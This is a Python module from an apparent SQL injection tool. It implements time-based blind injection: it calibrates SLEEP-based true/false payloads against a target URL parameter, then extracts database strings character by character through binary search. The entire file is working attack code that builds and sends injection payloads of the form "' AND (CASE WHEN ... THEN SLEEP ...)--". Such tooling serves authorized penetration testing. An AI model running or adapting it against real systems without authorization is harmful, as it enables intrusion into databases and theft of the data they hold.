import asyncio
from sqmapx.core.dbms import DBMS
from sqmapx.utils.logger import setup_logger

log = setup_logger()

class TimeExtractor:
    def __init__(self, requester, method, url, param, params, dbms_name,
                 sleep_seconds: int = 2, baseline: float = 0.0):
        self.req = requester
        self.method = method
        self.url = url
        self.param = param
        self.params = params
        self.dbms = DBMS(dbms_name or "sqlite")
        self.sleep_seconds = sleep_seconds
        self.baseline = baseline
        self.threshold = 1.0
        self.base_value = ""
        self.max_len = 200

    async def _send(self, payload: str) -> float:
        p = dict(self.params)
        p[self.param] = payload
        if self.method == "GET":
            r = await self.req.request("GET", self.url, params=p)
        else:
            r = await self.req.request(self.method, self.url, data=p)
        return r["elapsed"] if r else 0.0

    async def _check(self, sql: str) -> bool:
        if self.dbms.name == "sqlite":
            payload = f"{self.base_value}' AND (CASE WHEN ({sql}) THEN SLEEP({self.sleep_seconds}) ELSE 0 END)--"
        else:
            sleep_expr = self.dbms.sleep_expr(self.sleep_seconds).format(cond=sql)
            payload = f"{self.base_value}' AND {sleep_expr}--"
        elapsed = await self._send(payload)
        log.info(f"[time-dbg] payload={payload[:120]} elapsed={elapsed:.2f} threshold={self.threshold:.2f}")
        return elapsed > self.threshold

    async def calibrate(self) -> bool:
        # Try candidate baselines in order — 1, 2, 3 are valid IDs in our test DB
        # and any real one. Empty / 0 usually returns no rows and can't trigger SLEEP.
        for base in ["1", "2", "3"]:
            p = dict(self.params)
            p[self.param] = base
            r = await self.req.request("GET", self.url, params=p) if self.method == "GET" \
                else await self.req.request(self.method, self.url, data=p)
            if not r:
                continue

            self.base_value = base
            self.baseline = r["elapsed"]
            self.threshold = max(1.0, self.baseline + self.sleep_seconds * 0.5)

            if self.dbms.name == "sqlite":
                t_payload = f"{base}' AND (CASE WHEN (1=1) THEN SLEEP({self.sleep_seconds}) ELSE 0 END)--"
                f_payload = f"{base}' AND (CASE WHEN (1=2) THEN SLEEP({self.sleep_seconds}) ELSE 0 END)--"
            else:
                t_payload = f"{base}' AND {self.dbms.sleep_expr(self.sleep_seconds).format(cond='1=1')}--"
                f_payload = f"{base}' AND {self.dbms.sleep_expr(self.sleep_seconds).format(cond='1=2')}--"

            t_elapsed = await self._send(t_payload)
            f_elapsed = await self._send(f_payload)

            log.info(f"[time-dbg] base='{base}' true={t_elapsed:.2f}s false={f_elapsed:.2f}s threshold={self.threshold:.2f}")

            if t_elapsed > self.threshold and f_elapsed < self.threshold:
                log.success(f"[time] calibrated with base='{base}': sleep={t_elapsed:.2f}s baseline={f_elapsed:.2f}s")
                return True

        log.warning("Calibration failed on all base values")
        return False

    async def _extract_char(self, expr: str, pos: int) -> str:
        sub = self.dbms.substr(expr, pos, 1)
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            sql = f"{self.dbms.ascii_expr(sub)} > {mid}"
            if await self._check(sql):
                lo = mid + 1
            else:
                hi = mid
        if lo < 32 or lo > 126:
            return None
        return chr(lo)

    async def extract_string(self, expr: str, max_len: int = None) -> str:
        if max_len is None:
            max_len = self.max_len
        result = []
        for pos in range(1, max_len + 1):
            sql_len = f"LENGTH({expr}) >= {pos}"
            if self.dbms.name == "mssql":
                sql_len = f"LEN({expr}) >= {pos}"
            if not await self._check(sql_len):
                break
            ch = await self._extract_char(expr, pos)
            if ch is None:
                break
            result.append(ch)
            log.info(f"[time] pos {pos}: '{ch}' -> {''.join(result)}")
        return "".join(result)